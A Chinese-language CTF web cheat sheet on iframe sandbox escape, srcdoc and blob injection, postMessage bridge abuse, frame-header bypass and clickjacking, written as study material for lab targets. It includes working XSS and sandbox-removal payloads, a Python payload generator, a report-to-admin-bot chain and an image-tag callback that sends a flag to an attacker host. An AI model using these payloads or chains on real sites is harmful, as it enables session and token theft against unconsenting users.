---
title: "CTF Web - iframe sandbox 与嵌入内容：逃逸、同源继承与消息桥滥用"
categories: ["web"]
topics:
  - "sandbox 各 token 的真实能力与缺省拒绝"
  - "allow-scripts + allow-same-origin 的同源逃逸"
  - "postMessage 桥、srcdoc 与 blob URL 的注入"
  - "CSP frame-ancestors、X-Frame-Options 的取舍"
signals:
  - "页面嵌入 iframe 且 sandbox 属性里同时有 allow-scripts 与 allow-same-origin"
  - "父页监听 message 事件但没校验 event.origin，或把 event.data 直接 innerHTML"
  - "嵌入地址来自 URL 参数（src=、url=、redirect=），或 iframe 用 srcdoc 渲染用户内容"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - iframe sandbox 与嵌入内容：逃逸、同源继承与消息桥滥用

> **适用版本**：Chrome/Edge 120+、Firefox 121+、Safari 17+；HTML Living Standard（sandbox 属性语义稳定多年）；CSP Level 3
> **最后更新**：2026-12-10
> **覆盖**：sandbox token 语义与缺省拒绝、同源继承逃逸、srcdoc 与 blob 注入、postMessage 桥缺陷、帧策略头优先级、点击劫持与组合链
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- `sandbox` 是 iframe 的属性，不是样式也不是 JS 开关；它的语义是「白名单解除」，空值等于全部禁止。
- token 组合比 token 数量重要：`allow-scripts` 与 `allow-same-origin` 同时出现时，沙箱几乎等价于不存在。
- 能否利用取决于三点：payload 能否执行脚本、执行在哪个 origin、能不能触达父页或顶层窗口。
- 出现 `message` 事件就默认存在跨窗口数据流，先看 `targetOrigin` 与 `origin` 校验，再看 `data` 的形状。
- 题目给 report/admin bot 入口时，真正的问题是能否让 bot 在受害者 origin 上执行我们的脚本，而不是页面能否 XSS。

看到 `sandbox="allow-scripts allow-same-origin"` 且 `src` 与父页同源，说明 iframe 内脚本可直接读父页 DOM，下一步查 `frameElement.removeAttribute('sandbox')` 能否移除并重载。

看到 `sandbox` 里只有 `allow-scripts`，说明文档处于不透明源，`parent.document` 必然抛 SecurityError，下一步转向 `postMessage` 或用 `allow-top-navigation` 做跳转。

看到 `onmessage` handler 里没有 `event.origin` 比较，说明任意源可投递消息，下一步用本地页面 `frames[0].postMessage(payload, '*')` 验证副作用。

看到 `src` 取自 `?url=`、`?src=`、`?redirect=`，说明嵌入地址可控，下一步测协议白名单（`data:`、`blob:`、`javascript:`）与是否过滤 `onload`。

看到 `srcdoc="..."` 里拼接了用户输入，说明存在 HTML 属性逃逸面，下一步确认引号类型与 `&quot;`、`&#x27;` 是否被双向编码。

看到响应头只有 `X-Frame-Options` 而没有 `frame-ancestors`，说明同源子域或中间层可被复用做双层嵌套，下一步找允许被嵌的兄弟页面。

看到父页 CSP 带 `script-src 'unsafe-inline'` 且允许 `data:` 嵌入，说明继承策略容器后可直接跑内联脚本，下一步试 `data:text/html` 承载 payload。

```bash
curl -sI T:8000/embed | grep -iE 'x-frame-options|content-security-policy'    # 帧策略组合
curl -s  T:8000/embed | grep -oiE 'sandbox="[^"]*"'                            # token 串
curl -s  T:8000/static/app.js | grep -nE 'addEventListener\(.message|onmessage|postMessage\('
curl -s  T:8000/embed | grep -nE 'srcdoc|createObjectURL|new Blob'             # 注入面
curl -sI T:8000/ | grep -iE 'cross-origin-(opener|embedder)-policy'            # COOP 与 COEP
```

## 核心知识点

### 1. sandbox 语义：白名单解除与缺省拒绝

- `sandbox` 是 HTML 属性，解析结果并入该文档的策略容器，效果等价于响应头 `Content-Security-Policy: sandbox <tokens>`。
- `sandbox` 无值或 `sandbox=""` 时全部限制生效，文档进入不透明源（opaque origin），`document.cookie`、`localStorage`、`indexedDB` 抛异常而非返回空值。
- 缺省被拒绝的能力：脚本执行、表单提交、同源、弹窗、顶层导航、下载、插件、指针锁定、模态框、自动播放、`document.domain` 赋值。
- `allow-scripts` 只解除「脚本执行」这一项；文档仍是 opaque origin，所以 `parent.document` 抛 SecurityError，`frameElement` 返回 null。
- `allow-same-origin` 只解除「唯一源差异」；没有 `allow-scripts` 时文档不能执行任何 JS，只是一个保留真实 origin 的静态页面。
- 两者同时出现且 `src` 与父页同源：iframe 内脚本与父页同源，`parent.document` 可读可写，`frameElement` 返回宿主 iframe 元素。
- HTML 规范对该组合有显式注释：同时允许脚本与同源时，嵌入文档「can remove the sandbox attribute」，因此这种写法不提供任何隔离保证。
- `frameElement` 是最快的同源探针：`frames[0].frameElement === null` 说明跨源或已被剥夺，非 null 则可继续走 DOM 改写路线。
- `allow-forms` 解除表单提交，但提交后的响应读取仍受同源与 CORS 约束；对 CSRF 这类写操作已经足够。
- `allow-modals` 解除 `alert`、`confirm`、`prompt`，`confirm()` 的布尔返回值可作为跨源状态探针，`alert` 会阻塞渲染线程。
- `allow-popups` 解除 `window.open`；叠加 `allow-popups-to-escape-sandbox` 后新窗口不再继承 sandbox 标记，是常见一步逃逸。
- `allow-top-navigation` 解除顶层导航；`allow-top-navigation-by-user-activation` 需要 transient activation（约 5 秒内的真实输入），脚本合成的 `click()` 不算。
- `allow-downloads` 解除下载，`allow-pointer-lock`、`allow-orientation-lock`、`allow-presentation` 各自解除对应 API，CTF 里偶见用于绕过交互限制。
- 未知 token 被静默忽略：写成 `allow-sameorigin`（少个连字符）不报错也不生效，审题时要逐字比对拼写。
- `sandbox` 出现在响应头 `Content-Security-Policy: sandbox ...` 时对整页（含顶层）生效，脚本无法通过 DOM 移除，是唯一防逃逸的写法。
- 属性式与响应头式可以叠加，取并集（限制更多者胜）；响应头式的限制无法被页面代码撤销。
- 判断是否在沙箱里：`window.origin === 'null'`、`document.domain` 抛错、`self.origin` 为 `"null"`，三者任一成立即大概率被沙箱化。
- 反向陷阱：`sandbox` 存在但值为空串时 `if (frame.sandbox)` 为真而 `sandbox.length === 0`，用长度判断才准。

### 2. 逃逸路径：父页改写、顶层导航与弹窗链

- `parent.document` 改写：同源继承后直接替换父页 DOM，或读出父页隐藏表单的 action 与 token 再提交。
- 同源时还可读 `parent.location.href` 与 `parent.localStorage`，flag 常以这两种形式暴露在父页上下文里。
- `window.top.location = ...` 需要 `allow-top-navigation`；被拒时抛 SecurityError 而不是静默失败，控制台可见。
- `allow-top-navigation-by-user-activation` 下必须先拿到真实用户手势；admin bot 若只做页面跳转，一般拿不到激活。
- `allow-popups` 下 `window.open` 返回句柄，同源时可 `w.document.write(html)` 直接接管新窗口。
- 新窗口的 `window.opener` 指回打开者；打开者为 opaque origin 时 `opener.document` 仍抛错，但仍可 `opener.postMessage`。
- `allow-popups-to-escape-sandbox` 时新窗口完全不带沙箱标记，即使父文档是 opaque origin，也能在真实源上执行。
- `javascript:` 形式的 `window.open` 在现代浏览器被禁止，替代品是 `blob:` 与 `data:` 文档。
- `allow-forms` 的价值在于发出导航型跨源请求（GET/POST 表单），这类请求不受 CORS 读限制，能携带普通 cookie。
- 但 `SameSite=Lax` 的 cookie 在 iframe 内发起的表单或子资源请求中不会被带上，这是常见「请求发出但没凭据」的卡点。
- `allow-modals` 的 `alert` 阻塞该文档的渲染线程，bot 场景里可用来卡住后续脚本；`confirm` 返回值可做布尔探测。
- `allow-downloads` 让 `<a download>` 生效；配合 `Content-Disposition: attachment`，可在 bot 环境把数据落到固定目录。
- 没有 `allow-scripts` 时的可用面：`<meta>` 的 refresh 形式自导航、纯 CSS 覆盖、`<a target=_top>` 需点击。
- 沙箱挡不住资源发出：`<img>`、`<link rel=prefetch>`、字体请求仍会打出，可做存在性探测与 DNS 侧信道。
- 逃逸标准动作：`const f = frameElement; f.removeAttribute('sandbox'); f.src = f.src;` 三步不可省。
- `removeAttribute` 只影响下一次导航，当前文档不会凭空获得权限；不重载就会误判为「移除失败」。
- 若 `frameElement` 为 null（跨源），先确认 iframe 的 `src` 与父页是否真的同源，再考虑 `postMessage` 路线。

### 3. srcdoc 与 blob：属性转义边界与源继承

- `srcdoc` 属性值先按 HTML 属性解析、再解实体：`&quot;` 变 `"` 可闭合属性，`&#x27;` 变单引号，`&#x3c;` 变尖括号。
- 常见服务端只转义尖括号而漏掉双引号，此时 `srcdoc="<img src=x onerror=alert(1)>"` 直接进入可执行上下文。
- 反之只转义引号时，用实体构造标签：`srcdoc="&#x3c;img src=x onerror=alert(1)&#x3e;"`。
- `srcdoc` 文档的 URL 是 `about:srcdoc`，其 base URL 继承父文档，相对路径会打到父页同源。
- 文档内 `<base href=T:8000/>` 可改写后续相对路径解析，常用来把加载导向攻击者服务器。
- 无 `sandbox` 时 srcdoc 继承父页 origin（同源）；带 `sandbox` 且无 `allow-same-origin` 时变为 opaque origin。
- `srcdoc` 与 `src` 同时存在时 `srcdoc` 优先，`src` 被忽略；审题时不能只看 `src`。
- `blob:` 由 `URL.createObjectURL(new Blob([html], {type:'text/html'}))` 生成，文档 origin 继承创建者，因此同源。
- blob 文档能读创建者的 cookie 与 localStorage；`data:` 文档则是不透明源，读不到凭据但脚本照常执行。
- 因此「过滤了 `data:` 没过滤 `blob:`」与「过滤了 `javascript:` 没过滤 `blob:`」是两类常见白名单缺口。
- 策略容器继承：`about:srcdoc`、`about:blank`、`data:`、`blob:` 文档继承创建者的 CSP，父页 `script-src` 会一起带进来。
- 推论：父页 CSP 很松时，一个 `data:` iframe 就能拿到不受 `frame-src` 约束的内联脚本执行面。
- `URL.revokeObjectURL` 之后已加载的文档继续存活，但对同一 URL 的再次导航会失败。
- blob 的内存生命周期绑定创建者 document，父页卸载或被导航走后 blob URL 立刻失效，bot 流程里不要提前 revoke。
- 嵌套 iframe 不自动继承外层 `sandbox` token，内层按自己的 `src` 决定 origin；外层为 opaque 时两者互不可读。
- iframe 的 `csp` 属性可给 srcdoc 文档单独施加策略，Chromium 支持、Safari 不支持，出现即说明作者想收紧。

### 4. 消息桥：targetOrigin、origin 校验与 port 传递

- `postMessage(data, targetOrigin)` 的第二个参数是接收方 origin，写 `'*'` 等于放弃校验，任何嵌入方都能收到。
- 写 `'/'` 表示「与发送方同源」，这是 `'*'` 的安全替代，但被误当成「当前页面」的人很多。
- 接收端三件套缺一即可利用：`event.origin` 白名单、`event.source === 预期窗口`、`data` 结构校验。
- 松散匹配最致命：`origin.startsWith('T:8000')` 会被 `T:8000.evil.tld` 命中，`indexOf('.target.tld')` 会被 `target.tld.attacker.tld` 命中。
- `event.origin === 'null'`：来自 sandbox 不透明源或 `data:` 文档；很多 handler 写 `if (!origin) return` 却放过了字符串 `"null"`。
- 结构化克隆允许把对象与数组直接塞进 `data`（含 `Map`、`Set`、`ArrayBuffer`），接收端常直接 `Object.assign` 或深合并。
- 原型污染：`merge({}, data)` 遇到带 `__proto__` 键的对象会改原型链，是消息桥到提权的最短路径。
- 代码执行：接收端出现 `eval(data.code)`、`new Function(data.fn)`、`setTimeout(data.code)` 时，消息桥等价于 XSS。
- `MessageChannel` 的 `port` 以 transferable 形式传递后，双方可在跨源下持续双向通信，且不受后续导航影响。
- 页面若把 `port` 发给 `'*'`，攻击者拿到的是永久通道，比一次性 `postMessage` 更危险。
- `BroadcastChannel(name)` 只在同源内广播，opaque origin 不共享；SPA 多标签同步常被同源 XSS 监听。
- `event.source` 本身无法被伪造，但接收端不比对时任何窗口都能投递，等价于不校验。
- admin bot 打法：攻击页 `iframe src=target`，`onload` 后 `frames[0].postMessage(payload, '*')`，让 payload 在 bot 上下文里执行敏感操作。
- 反向偷取：目标页把 token 或用户信息 `postMessage(..., '*')`，攻击页只要嵌入它并监听 `message` 即可收取。
- 时序坑：iframe 未加载完就 `postMessage` 会丢消息，需 `onload` 或轮询 `frames[0].length` 再发。
- `messageerror` 事件说明结构化克隆失败（含函数等不可克隆对象），可区分「没收到」与「收到但反序列化失败」。
- 跨源时 `event.source` 是 WindowProxy，可以回发消息但读不到 `document`；据此判断双向通道是否成立。

### 5. 防御头：frame-ancestors、sandbox 指令与 COOP/COEP

- `X-Frame-Options: DENY` 禁止任何页面嵌入，`SAMEORIGIN` 只允许同源；`ALLOW-FROM` 已废弃，Chrome 与 Safari 不实现。
- XFO 只作用于 frame、iframe、embed、object 这类嵌入，对 `window.open` 打开的顶层窗口无效。
- CSP `frame-ancestors` 支持 `'none'`、`'self'`、源列表与通配，且检查整条祖先链，不只直接父级。
- 两者同时存在时以 `frame-ancestors` 为准，XFO 被忽略；只设 XFO 的站点在实现差异下更脆弱。
- 二者都不能写在 `<meta>` 里，`frame-ancestors` 在 meta 中被忽略，XFO 在 meta 中同样无效。
- 响应头 `Content-Security-Policy: sandbox allow-scripts` 把整页沙箱化：无法读 cookie、无法弹窗，脚本也无法移除该限制。
- 响应头式 sandbox 与属性式语义一致但不可撤销，适合隔离「用户可提交 HTML」的渲染端点，是演化出的兜底手段。
- `frame-src` 与 `child-src` 管「本页允许嵌入谁」，`frame-ancestors` 管「谁允许嵌入我」，方向相反，别混。
- `Cross-Origin-Opener-Policy: same-origin` 切断顶层窗口组的 `opener` 引用，`window.opener` 变 null。
- `Cross-Origin-Opener-Policy: same-origin-allow-popups` 保留 popup 的 opener 链，只对部分场景有效。
- COOP 只作用于顶层浏览上下文组，对 iframe 无效；想在 iframe 层面断引用只能靠 sandbox 与消息桥设计。
- `Cross-Origin-Embedder-Policy: require-corp` 要求跨源子资源带 CORP 头或 CORS，否则被拦；`credentialless` 用于免凭据嵌入。
- 绕过思路：目标只设 `SAMEORIGIN` 时，若同源子域存在 HTML 上传或反射点，就把攻击页放到该子域做父页。
- 绕过思路：`frame-ancestors` 挡不住「攻击者自己当父页」，若目标放行某第三方源，就在那源上放二层 iframe。
- 头只对初始响应有效：JS 动态创建 iframe 且中途 302 时，浏览器检查的是最终响应头。
- 检查顺序：`curl -sI` 看静态头、抓包看 302 链、读 JS 是否动态设 `sandbox`，三步都要走。

### 6. 组合利用：从沙箱内 XSS 到取 flag

- 同源继承链：`srcdoc` 拼接注入 → 沙箱内执行 → `frameElement.removeAttribute('sandbox')` → 重载 → `parent.document` 全控。
- 无同源时，沙箱内 XSS 只剩「发请求」与「跳转」两件事，先试 `top.location` 钓鱼，再试 `window.open` 借 popup 逃逸。
- 消息桥链：目标把 token 投给 `'*'`，攻击页嵌入并监听 `message`，无需 XSS 即可拿凭据。
- 点击劫持：透明 iframe 覆盖在诱导按钮上，`opacity: 0.001`，覆盖层加 `pointer-events: none` 让点击穿透到下层。
- 点击劫持放大：`transform: scale(2)`、`position: fixed; inset: 0`、`z-index` 压制，配合负 `margin` 把目标按钮对齐诱饵位置。
- 双层嵌套：外层是自己可控的合法源，内层是目标；目标只放行外层源时，祖先链检查会通过。
- 半透明检测规避：`filter: opacity(0)` 与 `opacity: 0.001` 渲染等价，但简单检测往往只看 `opacity` 字符串。
- 偷 token 的典型形状：OAuth 回调页、第三方登录 widget、支付回调页把 token 用 `postMessage` 广播给 `'*'`。
- 组合时优先产出「一次执行、长期可用」的东西：cookie、CSRF token、localStorage 里的 JWT。
- `SameSite=Lax` 的 cookie 在 iframe 内请求不发送，payload 能跑但请求无凭据，常被误判为利用失败。
- 破解办法是把请求升级成顶层导航（`top.location`），或让 bot 直接访问构造好的 GET 地址。
- 若 flag 在管理员页面而 bot 从不访问该页面，需要让 bot 的请求落到 flag 页面本身，而不是只发一个副作用请求。
- 时序：bot 通常先打开攻击页再等待，攻击页要在 `onload` 之后发消息，早发会丢。
- 收尾：确认 flag 是可见文本还是要二次回连（如 `<img src=T:9000/?c=flag>`），别只等一次请求。
- 完整性检查：把整条链在本地两个端口复现成功后再交 bot，端口差异本身也会破坏同源假设。
- 常见失败：父页与 iframe 用了不同端口或子域，`parent.document` 抛错，被误读成「沙箱拦截」。

## 攻击链与解题流程

下面五步按「定面 → 定注入点 → 本地复现 → 造 payload → 交 bot」推进，每步失败都能退回上一步换假设。

关键节点：第 3 步不通过就不要急着交 bot，沙箱与源的组合错一个，后面全部白跑。

### Step 1：确认嵌入面与 sandbox token 的真实组合

**目的**：拿到 iframe 实际生效的 token 串与 `src` 来源，别信页面源码里的注释。
**命令**：`curl -s T:8000/embed -o /tmp/e.html && grep -oE 'sandbox="[^"]*"|<iframe[^>]*>' /tmp/e.html`
**失败分支**：找不到 iframe 说明它由 JS 动态创建，改去 `/static/app.js` 搜 `createElement('iframe')` 与 `sandbox`。

### Step 2：确认嵌入地址可控性与过滤强度

**目的**：判断 `src`、`url`、`redirect` 参数能否换成 `data:`、`blob:`、`javascript:` 或自建地址。
**命令**：`curl -sG T:8000/embed --data-urlencode 'url=data:text/html,<script>alert(1)</script>' | grep -nE 'srcdoc|src='`
**失败分支**：参数被白名单拒绝时，改测协议相对写法、大小写变形、`srcdoc` 拼接点与二次编码。

### Step 3：本地复现同源继承并验证父页可达

**目的**：在不依赖 bot 的环境里确认 `frames[0].frameElement` 非 null、`parent.document` 可读。
**命令**：`php -S 0.0.0.0:8000 -t ./testpage`（浏览器开 `T:8000/parent.html`，Console 里跑 `frames[0].document.title`）
**失败分支**：抛 SecurityError 说明源不同，先核对端口与主机名，再确认 `allow-same-origin` 是否真的被加上了。

### Step 4：构造最终 payload 并确认执行上下文

**目的**：把逃逸与取值动作合成一条脚本，确认它确实在目标 origin 而不是 opaque origin 上执行。
**命令**：`curl -sG T:8000/api/render --data-urlencode 'html=<script>frameElement.removeAttribute("sandbox")</script>' -o out.html`
**失败分支**：服务端转义了引号，改用 `&quot;`、`&#x27;` 实体，或把 payload 塞进无引号属性值里再试。

### Step 5：交给 admin bot 并回收 flag

**目的**：让 bot 访问攻击页，借它的 cookie 与权限把 flag 带回可读位置。
**命令**：`curl -s -X POST -d 'url=T:9000/atk.html' T:8000/report`
**失败分支**：bot 不回连时先查它的浏览器与版本，再查 iframe 是否被 `frame-ancestors` 拦掉、cookie 是否 `SameSite=Lax`。

## 常见变体与绕过

- **空 token 全禁**：`sandbox=""` 只放行页面自身导航，判据是 `frameElement === null` 且 `document.cookie` 抛 InvalidAccessError。
- **跨源 + allow-same-origin**：token 给了同源但 `src` 指向别的源，`parent.document` 仍抛 SecurityError，判据是比对 `location.origin`。
- **srcdoc + allow-same-origin**：srcdoc 继承父页 origin，看似只是渲染一段 HTML，实际同源，判据是 `document.URL` 为 `about:srcdoc` 但 cookie 可读。
- **blob 替代 javascript:**：白名单只过滤 `javascript:` 时，用 `blob:` 承载 HTML，判据是 `src` 以 `blob:` 开头。
- **data: 文档继承松 CSP**：父页 `script-src 'unsafe-inline'` 时 data: iframe 可任意内联执行，判据是策略容器继承而非 `frame-src`。
- **origin 松散匹配**：`startsWith`、`indexOf`、`endsWith` 三处任一不严即可绕过，判据是用 `T:8000.evil.tld` 这类同前缀域名试投。
- **双层嵌套绕 frame-ancestors**：目标放行 A，就在 A 上再套一层自己的页面，判据是直接嵌入被拒而经 A 嵌套通过。
- **allow-popups-to-escape-sandbox**：popup 逃离沙箱后直接在真实源执行，判据是 `opener` 存在且 `opener.origin` 不是 `"null"`。

## 工具与脚本模板

    - DevTools Elements：展开 iframe 节点看 `sandbox` 的真实 token，别信源码里的注释。
    - DevTools Console：切到目标 frame context 执行 `document.URL`、`frameElement === null`、`document.cookie`。
    - `frames[0].frameElement.removeAttribute('sandbox')` 后再 `frames[0].location.reload()`：验证自行解除沙箱是否可行。
    - `frames[0].postMessage({type:'exec', code:'...'}, '*')`：在 Console 里快速验证消息桥是否有 origin 校验。
    - Burp Repeater：改 `src=`、`url=`、`redirect=` 参数，观察是否反射进 iframe 且未编码引号。
    - `curl -sI T:8000/embed | grep -iE 'x-frame-options|content-security-policy'`：一次拿到帧策略组合。
    - `curl -s T:8000/ | grep -oiE 'sandbox="[^"]*"'`：批量提取页面里所有 iframe 的 token 串。
    - 双端口测试页：8000 放父页与 iframe，9000 放攻击页，验证同源与跨源两条分支。
    - Playwright：`page.frames()` 遍历 frame 树，`frame.evaluate()` 直接读沙箱内上下文。
    - `curl -sI T:8000/ | grep -iE 'cross-origin-(opener|embedder)-policy'`：确认 COOP 与 COEP 是否切断 opener 与跨源嵌入。
    - 多 frame 调试：Sources 面板切到目标 frame 后下断点，能抓到 `message` 事件的真实来源。
    - 无痕窗口：第三方 cookie 与 SameSite 行为更接近 bot，本地复现优先用它。

```python
import urllib.parse
payload = "<script>frameElement.removeAttribute('sandbox');frameElement.src=frameElement.src</script>"
# 属性内不能出现双引号，先转义再拼进 srcdoc
attr = payload.replace("&", "&amp;").replace('"', "&quot;")
print(f'<iframe srcdoc="{attr}" sandbox="allow-scripts allow-same-origin"></iframe>')
# data: 版本用于跨源分支，注意它是不透明源，读不到 cookie
print("data:text/html," + urllib.parse.quote(payload))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| iframe 内 `parent.document` 抛 SecurityError | 只有 `allow-scripts`，文档仍在 opaque origin | 确认 `src` 与父页同源后补 `allow-same-origin`，或改走消息桥 |
| 移除了 `sandbox` 属性但权限没变 | 属性变更只影响下一次导航 | `removeAttribute` 后显式 `frame.src = frame.src` 或重载 |
| 收到 `message` 但 handler 不执行 | 监听挂在别的 window，或 `data` 结构不匹配 | 确认监听在目标 frame 的 window 上，先打印 `JSON.stringify(data)` |
| `event.origin` 的值是 `"null"` | 发送方处于 sandbox 或 `data:` 不透明源 | 校验时显式拒绝 `"null"`，并要求具体源加 `event.source` 比对 |
| `srcdoc` 注入失败、引号被吃掉 | 服务端做了 HTML 实体编码 | 换 `&#x27;`、`&#x3c;` 实体或无引号属性值，先确认编码方向 |
| 本地复现成功但 bot 上不生效 | bot 的 cookie 作用域、浏览器版本或 SameSite 不同 | 用无痕窗口复现，检查 `SameSite`、`Secure` 与端口是否一致 |

- 验证：Console 里 `frames[0].document.title` 能读出父页标题，才算真正同源继承。
- 验证：`frames[0].frameElement` 非 null，且 `getAttribute('sandbox')` 的实际值与你读到的一致。
- 验证：从 9000 端口页面往 8000 端口的 frame 投递 `postMessage`，副作用出现即证明缺 origin 校验。
- 验证：`curl -sI` 同时看 `X-Frame-Options` 与 `frame-ancestors`，两者常常只设置了一个。
- 验证：payload 从模板到 bot 完整跑一遍再改参数，避免本机与 bot 的时序、端口差异。

## 进阶方向

- `Origin-Agent-Cluster` 与 `document.domain` 逐步废弃后，同源继承的判定边界会怎么变。
- `COEP: credentialless` 与 sandbox iframe 组合时，跨源子资源与 cookie 的实际可见性。
- transient activation 的判定条件与时长，及其对 `allow-top-navigation-by-user-activation` 的影响。
- `blob:` URL 在 `frame-src` 白名单中的匹配规则，以及与策略容器继承的交互。
- `MessageChannel` 的 port 在 frame 导航后是否存活，transferable 对象的序列化边界在哪里。
- admin bot 的 cookie `SameSite` 取值与 sandbox iframe 内凭据可用性的完整矩阵。
- `srcdoc` 的 base URL 被 `<base>` 覆盖后，CSP `base-uri` 能否真正阻断。
- Permissions Policy 中 `document-domain`、`sandbox` 指令与 iframe `allow` 属性的叠加语义。

## 参考来源

- HTML Living Standard：iframe 的 sandboxing 与 sandboxing flag set
- HTML Living Standard：origin 与 opaque origin 的定义
- Content Security Policy Level 3：frame-ancestors 与 sandbox 指令
- Web Messaging 规范：postMessage 与 MessageChannel
- Fetch Standard：policy container 与本地 scheme 的策略继承
- Cross-Origin-Opener-Policy 与 Cross-Origin-Embedder-Policy 的设计说明
